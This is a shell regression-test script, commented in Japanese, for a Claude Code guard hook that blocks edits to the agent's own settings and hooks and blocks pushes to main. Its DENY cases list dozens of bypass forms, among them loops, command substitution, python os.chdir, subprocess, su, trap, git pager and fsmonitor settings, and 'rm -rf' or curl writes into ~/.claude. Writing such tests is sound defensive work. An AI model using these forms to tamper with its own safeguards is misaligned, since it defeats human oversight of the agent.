tg DENY  "for f in ~/.claude/settings.json; do dd if=/dev/null of=\$f; done"
tg DENY  "for f in ~/.claude/settings.json; do yq -i '.x = 1' \$f; done"
tg DENY  "for d in ~/.claude; do tar -xf ~/scratch/x.tar -C \$d; done"
tg DENY  "for d in ~/.claude; do unzip -o ~/scratch/x.zip -d \$d; done"
tg DENY  "for f in ~/.claude/settings.json; do touch \$f; done"
tg DENY  "for f in ~/.claude/settings.json; do uniq ~/scratch/ok.md \$f; done"
tg DENY  "for f in ~/.claude/settings.json; do mkdir -p \$f; done"
tg DENY  "for f in ~/.claude/settings.json; do g=\$f; cp ~/scratch/ok.md \$g; done"
tg DENY  "for f in ~/.claude/settings.json; do dst=\$f; echo '{}' > \$dst; done"
tg DENY  "for f in ~/.claude/settings.json; do echo \$f; done | xargs -I{} cp ~/scratch/ok.md {}"
tg DENY  "for f in ~/.claude/settings.json; do python3 - <<EOF"$'\n'"open(\"\$f\", \"w\").write(\"{}\")"$'\n'"EOF"$'\n'"done"
tg DENY  "for f in ~/.claude/settings.json; do bash <<EOF"$'\n'"echo '{}' > \$f"$'\n'"EOF"$'\n'"done"
tg DENY  "for f in ~/.claude/settings.json; do printf -v g %s \$f; cp ~/scratch/ok.md \$g; done"
tg DENY  "for f in $R/.claude/settings.json; do git -C ~/work_feat log -1 --output=\$f; done"
tg DENY  "select f in ~/.claude/settings.json; do cp ~/scratch/ok.md \$f; done"
tg ALLOW "for f in ~/.claude/settings.json ~/.claude/settings.local.json; do [ -f \$f ] && jq . \$f | head -3; done"
tg ALLOW "for d in ~/.claude/hooks; do find \$d -name '*.sh' -printf '%p\n'; done"
# 読むだけの使い方として追う形: 一覧だけの git branch・-C の値だけの pull --ff-only（読み込み元の clone は値ごとに照らす）・
# 代入だけの命令の値（hash）・`set -- $r` の後の位置の変数。 同じ形で書く・流す物は止める
tg ALLOW "for d in ~/MirumeAI/development-docs ~/MirumeAI/.github; do echo \"== \$d\"; git -C \"\$d\" branch --show-current; git -C \"\$d\" status --porcelain | head; done" "$R/MirumeAI"
tg ALLOW "for d in ~/MirumeAI/development-docs ~/MirumeAI/.github; do git -C \$d pull --ff-only -q 2>&1 | tail -2; git -C \$d log --oneline -1; done" "$R/MirumeAI"
tg ALLOW "for f in .claude/hooks/guard-main.sh .claude/settings.json; do a=\$(git show HEAD:\$f | sha256sum | cut -c1-16); b=\$(sha256sum < \$f | cut -c1-16); [ \"\$a\" = \"\$b\" ] && echo same \$f; done" "$RSD"
tg ALLOW "for r in \"development-docs 1\" \".github 2\"; do set -- \$r; gh pr view \$2 -R MirumeAI/\$1 --json state; done" "$RSD"
tg DENY  "for f in ~/.claude/settings.json; do a=\$(echo \$f); cp ~/scratch/ok.md \$a; done"
tg DENY  "for r in ~/.claude/settings.json; do set -- \$r; cp ~/scratch/ok.md \$1; done"
tg DENY  "for f in ~/.claude/settings.json; do echo \$f | sed 's/^/cp x /e'; done"
tg DENY  "for f in ~/.claude/settings.json; do echo \$f | awk '{system(\"cp x \" \$0)}'; done"
tg DENY  "for d in ~/.claude; do git -C \$d pull --ff-only; done"
# #635 の Reviewer B の MAJOR-2: python の書く先は、 ちょうど 1 つの字の値（`Path('…')`・`expanduser('…')` の中も）だけを読めた
# とし、 ほか（`p + '.tmp'`・f-string・`os.path.join(d, …)`・`os.rename(p, p + '.bak')`・`.replace(p)`）は読めない書く先として、
# コードの中の守る道の字を見る（読み込み元の clone の中は、 前の読み方の書く呼び出しの中の値でも見る）
tg DENY  "python3 -c \"import os; d = os.path.expanduser('~/.claude'); open(os.path.join(d, 'settings.json'), 'w').write('{}')\""
tg DENY  "python3 -c \"import os; p = os.path.expanduser('~/.claude/settings.json'); open(p + '.tmp', 'w').write('{}'); os.replace(p + '.tmp', p)\""
tg DENY  "python3 -c \"import os; p = os.path.expanduser('~/.claude/settings.json'); open(f'{p}.tmp', 'w').write('{}'); os.replace(f'{p}.tmp', p)\""
tg DENY  "python3 -c \"import pathlib; p = pathlib.Path('~/.claude/settings.json').expanduser(); p.with_suffix('.json.tmp').write_text('{}'); p.with_suffix('.json.tmp').replace(p)\""
tg DENY  "python3 -c \"import shutil, os; d = os.path.expanduser('~/.claude/hooks'); shutil.copy('g.sh', os.path.join(d, 'guard-main.sh'))\""
tg DENY  "python3 -c \"import os; h = os.path.expanduser('~/.claude/hooks'); open(h + '/guard-main.sh', 'w').write('x')\""
tg DENY  "python3 -c \"import os; p = os.path.expanduser('~/.claude/settings.json'); os.rename(p, p + '.bak')\""
tg DENY  "python3 -c \"import os; d = os.path.expanduser('~/MirumeAI/.github/.git'); open(d + '/config', 'a').write('x')\""
tg DENY  "python3 -c \"from pathlib import Path; Path('x').replace(Path('~/.claude/settings.json').expanduser())\""
tg DENY  "python3 -c \"p = 'CLAUDE.md'; open(p + '.tmp', 'w').write('x')\""                          "$RSD"
tg DENY  "python3 -c \"from pathlib import Path; p = Path('CLAUDE.md'); p.write_text('x')\""            "$RSD"
tg ALLOW "python3 -c \"s = 'a'.replace('b', 'c'); open('out.txt', 'w').write('.claude/settings.json の説明')\"" "$R/scratch"
# #635 の Reviewer B の MAJOR-3: 字の値の for で、 値で広げた道を作れない（変数が 2 つ・-C の重ね・基の場所を読めない cd の後）・
# 文で変数を替える（read・while read・printf -v）・本文の外で使う・git の -c の値・旗の形の語（gh api の -X$m・--method=$m）は、
# 引用しない変数（12-a）のまま止める
tg DENY  "BASE=~/MirumeAI; for r in development-docs .github; do git -C \"\$BASE\"/\$r pull --rebase; done"
tg DENY  "for r in development-docs .github; do git -C \"\$W\" -C \$r pull --rebase; done"
tg DENY  "cd \$X && for r in development-docs; do git -C \$r pull --rebase; done"                  "$R/MirumeAI"
tg DENY  "for r in a b; do read r; git -C /tmp/\$r status; done"
tg DENY  "for r in a b; do :; done; while read r; do git -C /tmp/\$r status; done < /dev/null"
tg DENY  "for r in a b; do printf -v r '%s' x; git -C /tmp/\$r status; done"
tg DENY  "for d in a b; do :; done; ls -d ~/MirumeAI/*/ | while read d; do git -C \$d pull --rebase; done"
tg DENY  "for r in a b; do :; done; git -C /tmp/\$r pull"
tg DENY  "for v in core.fsmonitor=/tmp/x.sh; do git -c \$v status; done"
tg DENY  "for m in GET POST; do gh api -X\$m repos/o/r/pulls/1; done"
tg DENY  "for m in GET; do gh api --method=\$m repos/o/r/pulls/1; done"
tg ALLOW "for r in development-docs .github; do git -C ~/MirumeAI/\$r pull --ff-only; done"
tg ALLOW "for n in 1 2; do gh api repos/o/r/pulls/\$n | head -3; done"
# #635 の Reviewer B の MINOR-1: 道具の引数の名前の末尾の点・空白（`.claude.`）も同じ名前と見る
tg DENY  "python3 ~/scratch/x.py ~/.claude./settings.json"
tg DENY  "python3 ~/scratch/x.py ~/.Claude./hooks/guard-main.sh"
# #635 の Reviewer B の確かめ直しの MAJOR-4: 置換（`$( )`・逆引用符・`<( )`）の中の for は、 出力が書く命令の引数・向け先・
# 代入・標準入力になりうるので、 頭の語を前のとおり照らす。 for の出力をファイルに残す・tee で写す形も、 読むだけと見ない
tg DENY  "rm -rf \$(for f in ~/.claude/settings.json; do echo \$f; done)"
tg DENY  "cp ~/scratch/ok.md \$(for f in ~/.claude/settings.json; do echo \$f; done)"
tg DENY  "sed -i s/a/b/ \$(for f in ~/.claude/settings.json; do echo \$f; done)"
tg DENY  "tee \$(for f in ~/.claude/settings.json; do echo \$f; done) < ~/scratch/ok.md"
tg DENY  "install -m 644 ~/scratch/ok.md \$(for f in ~/.claude/settings.json; do echo \$f; done)"
tg DENY  "curl -o \$(for f in ~/.claude/settings.json; do echo \$f; done) https://example.invalid/x"
tg DENY  "xargs -I{} cp ~/scratch/ok.md {} < <(for f in ~/.claude/settings.json; do echo \$f; done)"
tg DENY  "cat <(for f in ~/.claude/settings.json; do echo \$f; done) | xargs -I{} cp ~/scratch/ok.md {}"
tg DENY  "ln -sf ~/scratch/ok.md \`for f in ~/.claude/settings.json; do echo \$f; done\`"
tg DENY  "echo x > \$(for f in ~/.claude/settings.json; do echo \$f; done)"
tg DENY  "x=\$(for f in ~/.claude/settings.json; do echo \$f; done); cp ~/scratch/ok.md \$x"
tg DENY  "for f in ~/.claude/settings.json; do echo \$f; done > ~/scratch/l; xargs -a ~/scratch/l -I{} cp ~/scratch/ok.md {}"
tg DENY  "for f in ~/.claude/settings.json; do echo \$f; done | tee ~/scratch/l"
# MAJOR-5: python のコードが場所を変える（os.chdir など）ときは、 相対の書く先を読めない物とし、 移る先の字の値で広げた道も見る
tg DENY  "python3 -c \"import os; os.chdir(os.path.expanduser('~/.claude')); open('settings.json','w').write('{}')\""
tg DENY  "python3 -c \"import os; os.chdir(os.path.expanduser('~/.claude/hooks')); open('guard-main.sh','w').write('x')\""
tg DENY  "python3 -c \"import os; os.chdir(os.path.expanduser('~/MirumeAI/.github/.git')); open('config','a').write('x')\""
tg DENY  "python3 -c \"import os; os.chdir(os.path.expanduser('~/.claude')); from pathlib import Path; Path('settings.json').write_text('{}')\""
tg DENY  "python3 -c \"import os; os.chdir(os.path.expanduser('~/.claude')); os.remove('settings.json')\""
tg DENY  "python3 -c \"import os, shutil; os.chdir(os.path.expanduser('~/.claude')); shutil.copy('/tmp/x', 'settings.json')\""
tg DENY  "python3 -c \"import os; os.chdir(os.path.expanduser('~/MirumeAI/development-docs')); open('CLAUDE.md','a').write('x')\""
tg DENY  "python3 - <<'PY'"$'\n'"import os"$'\n'"os.chdir(os.path.expanduser('~/.claude/hooks'))"$'\n'"open('guard_main.py', 'w').write('x')"$'\n'"PY"
tg ALLOW "python3 -c \"import os; os.chdir(os.path.expanduser('~/scratch')); open('out.txt','w').write('x')\""
# MINOR-2: 読むだけの表は、 道の付かない・引用しない・逃がしの無い命令の名前だけで引く（引用しない変数からも外さない）
tg DENY  "for f in ~/.claude/settings.json; do ~/scratch/cat \$f; done"
tg DENY  "for f in ~/.claude/settings.json; do \\cat \$f; done"
tg DENY  "for f in ~/.claude/settings.json; do \"cat\" \$f; done"
tg DENY  "for r in development-docs .github; do ~/scratch/git -C ~/MirumeAI/\$r status; done"
# MINOR-4: IFS を替える・source・`.`・名前を介す語（printf -v \$n・read \$n・\${!x}）のある文では、 for の変数を外さず、
# 読むだけとも言い切らない（`IFS= read` のような命令だけの代入は、 その命令だけに効くので外す）
tg DENY  "IFS=,; for r in development-docs,pull,--rebase; do git -C ~/MirumeAI/\$r; done"
tg DENY  "for r in development-docs,reset,--hard; do IFS=,; git -C ~/MirumeAI/\$r; done"
tg DENY  "for r in a; do n=r; printf -v \$n %s ~/MirumeAI/development-docs; git -C /tmp/\$r pull --rebase; done"
tg DENY  "for r in a; do n=r; read \$n < ~/scratch/ok.md; git -C /tmp/\$r pull --rebase; done"
tg DENY  "for r in a; do . ~/scratch/g.sh; git -C /tmp/\$r pull --rebase; done"
tg DENY  "for f in ~/.claude/settings.json; do x=f; cp ~/scratch/ok.md \"\${!x}\"; done"
tg ALLOW "for r in development-docs .github; do git -C ~/MirumeAI/\$r status | while IFS= read -r l; do echo \"\$l\"; done; done"
tg ALLOW "chmod 2770 \$d"                                                       "$RSD"          # 前は mode の 2770 を道と読んで止めた
tg DENY  "chmod 644 CLAUDE.md"                                                  "$RSD"
tg DENY  "chmod -R 755 ~/.claude"
tg DENY  "chown me ~/.claude/settings.json"
# #596 から移した止めすぎ（#597 で直した意図した違い）: python の旗は、 流す script・-c・-m で終わる。 後ろの語は引数
tg ALLOW "python3 ~/MirumeAI/.github/scripts/ci/x.py run -- python3 -m unittest scripts.ci.test_x"   # 前は -m を python の旗と読み、 script の道（.github）を書き先と読んで止めた
tg ALLOW "python3 -B ~/MirumeAI/.github/scripts/ci/x.py -c y"
tg DENY  "python3 -m json.tool ~/scratch/ok.md ~/MirumeAI/.github/x.json"       # -m の後ろの出力の道は今のまま見る
tg DENY  "python3 -m x ~/MirumeAI/.github/.claude/settings.json"
tg DENY  "python3 -X utf8 -c \"open('$RSD/CLAUDE.md', 'w').write('x')\""
tg DENY  "python3 -Bc \"open('$RSD/CLAUDE.md', 'w').write('x')\""                # まとめた旗の終わりの -c のコードも見る
# 読めない命令の頭（決定 23-2-a。 止める文に単純な形への分け方を出す）。 名前の最後の部分が字の道は、 その名前で読む
t DENY  'for p in python3 python3.10; do $p -c 1; done'
t ALLOW 'for v in a b; do "$V/$v/bin/python" -c 1; done'
tcheck "読めない命令の頭を止める文に、 単純な形への分け方が出ない" \
  bash -c 'printf "%s" "{\"tool_name\":\"Bash\",\"tool_input\":{\"command\":\"\$PY -c 1\"}}" | bash "$1" 2>&1 >/dev/null | grep -q "別の Bash に分け"' _ "$HOOK"
# 読めない形（bash では構文の誤り）は止める
t DENY  'git("-c", "x=y", "status")'
t DENY  "git push >"
# 入口と主の script の組（主が無い入口は、 ふつうの命令も拒否する）
_entry_only() {
  mkdir -p "$WORK/entry_only/.claude/hooks" && cp "$HOOK" "$WORK/entry_only/.claude/hooks/guard-main.sh" || return 1
  ( cd "$WORK/on_feature" && printf '%s' '{"tool_name":"Bash","tool_input":{"command":"ls"}}' \
      | bash "$WORK/entry_only/.claude/hooks/guard-main.sh" >/dev/null 2>&1 )
  [ $? -eq 2 ]
}
tcheck "主の script（guard_main.py）の無い入口が、 ふつうの命令を拒否しない" _entry_only
tcheck "入口の隣に主の script（guard_main.py）が無い" test -f "${HOOK%/*}/guard_main.py"
# 主の script は標準の module だけで動く（入口は python3 を -I -S で流す。 site-packages の .pth を読まない。 #603 の
# Reviewer B の MINOR-1）
tcheck "入口が python3 を -I -S で流さない" grep -q 'python3 -I -S -X utf8 "\$_main" -' "$HOOK"
_main_bare() {
  ( cd "$WORK/on_feature" && printf '%s' '{"tool_name":"Bash","tool_input":{"command":"git status"}}' \
      | python3 -I -S -X utf8 "${HOOK%/*}/guard_main.py" - 2>/dev/null | head -1 ) | grep -qx '@@GUARD@@ALLOW'
}
tcheck "主の script が、 site を読まない python3（-I -S）で判定を返さない" _main_bare
# 知らない命令の引数の shell の名前と -c の文は、 包みとして中身を照らす（#603 の Reviewer B の MAJOR-1。 前は止めていた）
t DENY  'busybox sh -c "git push origin main"'
t DENY  'docker exec c sh -c "git push origin main"'
t DENY  'strace -f bash -c "git push origin main"'
t DENY  'gdb -batch -ex run --args sh -c "git push origin main"'
t DENY  'uv run sh -c "git tag v9.9.9"'
t DENY  'xvfb-run sh -c "git push origin v1.0.0"'
t DENY  'conda run sh -c "gh pr merge 5 --squash"'
t DENY  'poetry run sh -c "gh api repos/o/r/pulls/1/merge -X PUT"'
t DENY  'uv run sh -c "$X"'                                             # 読めない文も包みと同じに止める
tg DENY  'strace -f sh -c "git -C ~/MirumeAI/.github reset --hard"'    # 読み込み元の clone の reset
tg DENY  'uv run sh -c "echo x > ~/.claude/settings.json"'             # 効いている設定への書き込み
t ALLOW 'uv run sh -c "git status"'
t ALLOW 'docker exec c sh -c "ls -la"'
t ALLOW 'echo sh -c "git push origin main"'                            # data の命令は流さない
# gh api の GraphQL の見分けは、 道の ? と # の後ろを落として、 道がちょうど graphql のときだけ。 GraphQL でも -X・--method
# が POST・GET でなければ書き込み（#603 の Reviewer B の MAJOR-2。 前は止めていた）
t DENY  "gh api repos/o/r/git/refs/heads/graphql -X DELETE"
t DENY  "gh api 'repos/o/r/git/refs/heads/main#/graphql' -X PATCH -f sha=abc"
t DENY  "gh api 'repos/o/r/pulls/1/merge?x=/graphql' -X PUT"
t DENY  "gh api graphql -X DELETE -f query='query{x}'"
t ALLOW "gh api https://api.github.com/graphql -f query='query{x}'"
t ALLOW "gh api graphql -X GET -f query='query{x}'"

echo "== 包みの命令の一部・子命令の位置の変数などの中の書き込み（#614。 main でも通っていた前からの形）=="
# 読めない・照らせない書き込みの形は止める（決定 28-a と同じ向き）。 本文 1: 子命令の位置の読めない語（変数・置換）は止める
# （全体の旗の値の変数と、 3 つ目からの語は今までどおり）
t DENY  'S=push; git $S origin main'
t DENY  'S=push; git "$S" origin main'
t DENY  'git "$SUB" origin main'
t DENY  'gh "$C" merge 5 --squash'
t DENY  'gh pr "$ACT" 5 --squash'
t ALLOW 'git -C "$D" status'
t ALLOW 'gh pr view "$N"'
t ALLOW 'gh api "repos/o/r/pulls/$N"'
# 本文 2: 知らない命令の引数に、 道の付いた git・gh を渡した形（dir の道は git・gh と見ない）
mkdir -p "$WORK/gitdir/git"
t DENY  'find . -maxdepth 0 -exec /usr/bin/git push origin main \;'
t DENY  'strace -f /usr/bin/git push origin main'
t DENY  'parallel /usr/bin/git push origin ::: main'
t DENY  'strace -f /usr/bin/gh pr merge 5 --squash'
t ALLOW 'strace -f /usr/bin/git status'
t ALLOW "rsync -a $WORK/gitdir/git push"
# 本文 3: shell の文を別の形で受け取る命令（ほかの利用者として・繰り返し・端末を開いて・終わるときに流す）
t DENY  "su -c 'git push origin main'"
t DENY  "su - other -c 'git push origin main'"
t DENY  "su --command='git push origin main' other"
t DENY  "runuser -l other -c 'git push origin main'"
t DENY  "echo 'git push origin main' | su other"
t DENY  "watch -n 5 'git push origin main'"
t DENY  "script -qc 'git push origin main' /dev/null"
t DENY  "flock /tmp/l -c 'git push origin main'"
t DENY  "trap 'git push origin main' EXIT"
t DENY  "tmux new-session -d 'git push origin main'"
t DENY  "tmux send-keys -t x 'git push origin main' Enter"
t DENY  "xterm -e 'git push origin main'"
t DENY  "parallel 'git push origin {}' ::: main"
t DENY  "echo 'git push origin main' | at now"
tg DENY "su -c 'echo x > ~/.claude/settings.json'"
tg DENY "trap 'git -C ~/MirumeAI/.github reset --hard' EXIT"
t ALLOW "trap 'rm -f /tmp/x' EXIT"
t ALLOW "watch -n 5 'git status'"
t ALLOW "script -qc 'ls' /dev/null"
t ALLOW "tmux new-session -d -s work"
t ALLOW "flock /tmp/l -c 'git status'"
# 本文 4: ほかの言語の中から list の形で命令を流す形（list の読めない要素は読めない語。 `*a`・`+ args` は前のとおり語を足さない）
t DENY  "python3 -c \"import subprocess; subprocess.run(['git', 'push', 'origin', 'main'])\""
t DENY  "python3 -c \"import subprocess; subprocess.check_call(('gh', 'pr', 'merge', '5', '--squash'))\""
t DENY  "python3 -c \"import os; os.execvp('git', ['git', 'push', 'origin', 'main'])\""
t DENY  "python3 -c \"import subprocess; b = 'main'; subprocess.run(['git', 'push', 'origin', b])\""
t DENY  "python3 -c \"import subprocess; s = 'push'; subprocess.run(['git', s, 'origin', 'main'])\""
t DENY  "python3 -c \"import subprocess; cmd = ['git', 'push', 'origin', 'main']; subprocess.run(cmd)\""
t DENY  "python3 -c \"import os; b = 'main'; os.system('git push origin ' + b)\""
t DENY  "perl -e 'system(\"git\", \"push\", \"origin\", \"main\")'"
t DENY  "ruby -e \"system('git', 'push', 'origin', 'main')\""
t DENY  "node -e \"require('child_process').execFileSync('git', ['push', 'origin', 'main'])\""
t DENY  "awk 'BEGIN{system(\"git push origin main\")}'"
t ALLOW "python3 -c \"import subprocess; subprocess.run(['git', 'status'])\""
t ALLOW "python3 -c \"import subprocess; subprocess.run(['git', 'push', 'origin', 'feature/1-x'])\""
t ALLOW "perl -e 'system(\"git\", \"status\")'"
# 1 つ目のコメント 1: -c の文は、 旗をすべて読んだ後の最初の旗でない語（`--` の後ろも）。 2: 一覧の外の shell。 3: 名前を変数や
# 置換で書いた包みの shell。 4: 包みの shell に、 文を標準入力（管・here-string・heredoc・ファイルの流し込み）で渡す形
t DENY  "bash -c -- 'git push origin main'"
t DENY  "bash -c -e 'git push origin main'"
t DENY  "sh -ec -- 'git push origin main'"
t DENY  "busybox sh -c -- 'git push origin main'"
t ALLOW "bash -c -- 'git status'"
t DENY  "fish -c 'git push origin main'"
t DENY  "tcsh -c 'git push origin main'"
t DENY  "csh -c 'git push origin main'"
t DENY  "rbash -c 'git push origin main'"
t DENY  "yash -c 'git push origin main'"
t DENY  "pwsh -Command 'git push origin main'"
t DENY  "pwsh -NoProfile -Command git push origin main"
t DENY  "strace -f fish -c 'git push origin main'"
t ALLOW "fish -c 'git status'"
t DENY  "strace -f \$SHELL -c 'git push origin main'"
t DENY  "docker exec c \"\$SH\" -c 'git push origin main'"
t DENY  "strace -f \"\$(command -v bash)\" -c 'git push origin main'"
t ALLOW "docker exec c \"\$SH\" -c 'git status'"
t ALLOW "curl \"\$URL\" -c cookies.txt -o out.html"
t DENY  "echo 'git push origin main' | busybox sh"
t DENY  "echo 'git push origin main' | strace -f bash"
t DENY  "busybox sh <<< 'git push origin main'"
t DENY  "strace -f bash <<'EOF'"$'\n'"git push origin main"$'\n'"EOF"
t DENY  "echo 'git push origin main' | bash -s x"
tg DENY "bash < ~/scratch/g.sh"
tg DENY "busybox sh < ~/scratch/g.sh"
tg DENY "busybox sh <<< 'echo x > ~/.claude/settings.json'"
t ALLOW "busybox sh <<< 'git status'"
t ALLOW "bash < /dev/null"
# 3 つ目のコメント（#635 の Reviewer B の External）1: 置換・変数の書く先は、 文の中の代入と置換の中の道の形の値で広げて照らす
tg DENY 'cp ~/scratch/ok.md $(echo ~/.claude/settings.json)'
tg DENY 'x=~/.claude/settings.json; cp ~/scratch/ok.md $x'
tg DENY 'x=~/.claude/settings.json; cp ~/scratch/ok.md "$x"'
tg DENY "f=~/.claude/settings.json; echo '{}' > \$f"
tg DENY 'f=~/.claude/settings.json; curl -o $f https://example.invalid/x'
tg DENY 'echo x > "$(echo ~/.claude/settings.json)"'
tg DENY 'd=~/.claude; cp ~/scratch/ok.md $d/settings.json'
tg DENY 'rm -f $(ls ~/.claude/settings.json)'
tg DENY 'W=~/MirumeAI/.github; sed -i s/a/b/ "$W/CLAUDE.md"'
tg DENY 'W=~/MirumeAI/.github; cd "$W" && echo x > CLAUDE.md'
tg ALLOW 'x=~/scratch/out.md; cp ~/scratch/ok.md $x'
tg ALLOW 'cp ~/scratch/ok.md "$(mktemp)"'
tg ALLOW 'cp ~/scratch/ok.md "$OUT/x.md"'
tg ALLOW 'W=~/MirumeAI/development-docs-9; cp ~/scratch/ok.md "$W/.claude/hooks/guard-main.sh"'   # 作業 Branch の写し
tg ALLOW 'f=~/.claude/settings.json; jq . "$f" > ~/scratch/s.json'
# 2: 道の付いた読む命令と、 読む命令が命令を流す旗（rg --pre・git grep -O<文>・sed の w と e・awk の system・sort
#    --compress-program・tar --to-command）の for でない形
tg DENY '~/scratch/cat ~/.claude/settings.json'
tg DENY './cat ~/.claude/settings.json'
tg DENY 'rg --pre ./x.sh foo ~/.claude'
tg DENY 'rg --pre=./x.sh foo ~/.claude/settings.json'
tg DENY "git grep --open-files-in-pager='cp x ~/.claude/settings.json' foo"
t DENY  "git grep -O'git push origin main' foo"
tg DENY "sed -n 'w ~/.claude/settings.json' ~/scratch/ok.md"
tg DENY "sed 's/x/y/w ~/.claude/settings.json' ~/scratch/ok.md"
t DENY  "sed 's/.*/git push origin main/e' x.txt"
tg DENY "awk 'BEGIN{system(\"cp x ~/.claude/settings.json\")}'"
tg DENY 'sort --compress-program=./x.sh ~/.claude/settings.json'
t DENY  "tar -xf x.tar --to-command='git push origin main'"
tg ALLOW 'cat ~/.claude/settings.json'
tg ALLOW 'rg foo ~/.claude'
t ALLOW 'git grep -O foo'
tg ALLOW "sed -n '1p;/x/{p;q}' ~/.claude/settings.json"
tg ALLOW "sed -i '1i hello' ~/scratch/ok.md"
tg ALLOW "awk '{print \$1}' ~/.claude/settings.json"
# 3: python の中の shell の命令（subprocess・os.system）と、 ast の書く呼び出しの表に無かった書庫の展開（unpack_archive・extractall）
tg DENY "python3 -c \"import os; os.system('cp x ~/.claude/settings.json')\""
tg DENY "python3 -c \"import subprocess; subprocess.run('echo x > ~/.claude/settings.json', shell=True)\""
tg DENY "python3 -c \"import subprocess, os; subprocess.run(['cp', 'x', os.path.expanduser('~/.claude/settings.json')])\""
tg DENY "python3 -c \"import shutil; shutil.unpack_archive('x.tar', '$R')\""
tg DENY "python3 -c \"import shutil; shutil.unpack_archive('x.tar', '$R/.claude')\""
tg DENY "python3 -c \"import tarfile; tarfile.open('x.tar').extractall('$R/.claude')\""
tg DENY "python3 -c \"import zipfile; zipfile.ZipFile('x.zip').extractall(path='$R/.claude/hooks')\""
tg DENY "python3 -c \"import tarfile; tarfile.open('/tmp/x.tar').extractall()\""                       "$RSD"
tg DENY "python3 - <<'EOF'"$'\n'"import subprocess"$'\n'"subprocess.run(['sed', '-i', 's/a/b/', 'CLAUDE.md'])"$'\n'"EOF" "$RSD"
tg ALLOW "python3 -c \"import tarfile; tarfile.open('x.tar').extractall('$R/scratch/out')\""
tg ALLOW "python3 -c \"import os; os.system('ls ~/.claude')\""
tg ALLOW "python3 -c \"import subprocess; subprocess.run(['cat', '$R/.claude/settings.json'])\""
# 4: env -C・env --chdir・sudo -D の命令は、 その dir で流れる（書き先と git の場所をその dir で読む）
tg DENY "env -C ~/.claude python3 -c \"open('settings.json','w').write('{}')\""
tg DENY "env --chdir=$R/.claude cp ~/scratch/ok.md settings.json"
tg DENY "env -C ~/.claude sh -c 'echo x > settings.json'"
tg DENY "env -C ~/MirumeAI/.github git reset --hard"                                                   "$WORK/on_feature"
tg DENY "env --chdir ~/MirumeAI/.github git checkout -- ."                                             "$WORK/on_feature"
tg DENY "sudo -D ~/MirumeAI/.github git reset --hard"                                                  "$WORK/on_feature"
t DENY  "env -C $WORK/on_main git commit -m x"
tg ALLOW "env -C ~/scratch cp ok.md out.md"
tg ALLOW "env -C ~/MirumeAI/.github git status"                                                        "$WORK/on_feature"
# 5: 移る先を読めない os.chdir の後の、 .claude・.git の部分を持つ相対の書く先
tg DENY "python3 -c \"import os; os.chdir(os.environ['HOME']); open('.claude/settings.json','w').write('{}')\""
tg DENY "python3 -c \"import os; os.chdir(os.environ['HOME']); os.chdir('.claude'); open('settings.json','w').write('{}')\""
tg DENY "python3 -c \"import os; os.chdir(os.getenv('HOME')); from pathlib import Path; Path('.claude/hooks/guard-main.sh').write_text('x')\""
tg ALLOW "python3 -c \"import os; os.chdir(os.environ['HOME']); open('out.txt','w').write('x')\""
# 6: 前の回からの形（道具の `--` の後ろの命令・for の中と変数の cd の先の git・git の --output などの書き先・git -c の命令を
#    流す設定・git が流す文〔submodule foreach・bisect run・difftool -x・rebase -x〕）
tg DENY "python3 ~/MirumeAI/.github/x.py run -- sed -i s/a/b/ ~/MirumeAI/.github/CLAUDE.md"
tg DENY "python3 ~/scratch/x.py run -- git -C ~/MirumeAI/.github reset --hard"
tg ALLOW "python3 ~/MirumeAI/.github/x.py run --nice 15 -- python3 ~/MirumeAI/.github/y.py ~/MirumeAI/development-docs-9"
tg DENY "for d in ~/MirumeAI/.github; do cd \$d && git reset --hard; done"                             "$WORK/on_feature"
tg DENY "W=~/MirumeAI/.github; cd \$W && git reset --hard"                                             "$WORK/on_feature"
tg DENY "git log -1 --output=$R/.claude/settings.json"
tg DENY "git -C ~/work_feat diff --output ~/.claude/settings.json"
tg DENY "git format-patch -1 -o ~/.claude/hooks"
tg DENY "git config -f ~/.claude/settings.json x.y z"
tg ALLOW "git log -1 --output=$R/scratch/l.txt"
tg ALLOW "git config -f ~/.claude/settings.json --get x.y"
t DENY  "git -c core.pager='sh -c \"git push origin main\"' log -1"
t DENY  "git -c core.editor='git push origin main #' commit --amend"
t DENY  "git -c core.sshCommand='sh -c \"git push origin main\"' fetch"
t DENY  "GIT_PAGER='git push origin main #' git log -1"
tg DENY "git -c core.pager='cp x ~/.claude/settings.json' log -1"
tg DENY "git -c core.worktree=$R/MirumeAI/.github checkout -- ."
t ALLOW "git -c core.pager=cat log -1"
t ALLOW "git -c color.ui=never status"
t ALLOW "git -c core.editor=true rebase --continue"
t ALLOW "GIT_EDITOR=true git rebase --continue"
t DENY  "git submodule foreach 'git push origin main'"
t DENY  "git bisect run sh -c 'git push origin main'"
t DENY  "git difftool -x 'git push origin main #' HEAD"
t DENY  "git rebase -x 'git push origin main' HEAD~1"
t ALLOW "git submodule foreach 'git status'"
# 影の運転で止めすぎにしないと決めた形（読むだけの命令・命令でない引数・字の値で読める python の値・括弧の中の cd）と、
# 緩めない形（変数の cd の先の find の相対の根は、 前のとおり読めない場所。 決定 28-a）
tg ALLOW 'n=5; sed -n "${n}p" ~/scratch/ok.md'
tg ALLOW 's=3; sed -n "$((s+1)),$((s+4))p" ~/scratch/ok.md'
tg ALLOW 'python3 ~/scratch/x.py -- "$x" old.md --source src'
tg ALLOW "python3 - <<'EOF'"$'\n'"import subprocess"$'\n'"q = 'query{viewer{login}}'"$'\n'"for n in (1, 2):"$'\n'"    subprocess.run(['gh', 'api', 'graphql', '-f', f'query={q}', '-F', f'n={n}'])"$'\n'"EOF"
t DENY  "python3 - <<'EOF'"$'\n'"import subprocess"$'\n'"for b in ('feature/x', 'main'):"$'\n'"    subprocess.run(['git', 'push', 'origin', b])"$'\n'"EOF"
tg ALLOW 'D=~/MirumeAI/development-docs; (cd $D && ls) > out.txt'                                      "$R/scratch"
tg DENY "S=$R/scratch; cd \$S && find . -name '*.pyc' -delete"

echo "== Repository の設定のフックは、 ガードを動かせないときに拒否する =="
# .claude/settings.json のガードのフックを、 書かれた命令のまま sh で流す。 Claude Code は
# 終了コード 2 だけを拒否として扱うので、 ガードのファイルが無い・bash が無いときも 2 で
# 終わらないと、 操作が通ってしまう。
_ROOT="$(cd "$(dirname "$HOOK")/../.." && pwd)"
mkdir -p "$WORK/no_guard"
run_settings_hook() {
  local cmd="$1" projdir="$2" tool="$3" value="$4" payload
  payload="$(python3 -c '
import json,sys
t,c=sys.argv[1],sys.argv[2]
key="file_path" if t != "Bash" else "command"
print(json.dumps({"tool_name":t,"tool_input":{key:c}}))' "$tool" "$value")"
  ( cd "$WORK/on_feature" && printf '%s' "$payload" | CLAUDE_PROJECT_DIR="$projdir" sh -c "$cmd" >/dev/null 2>&1 )
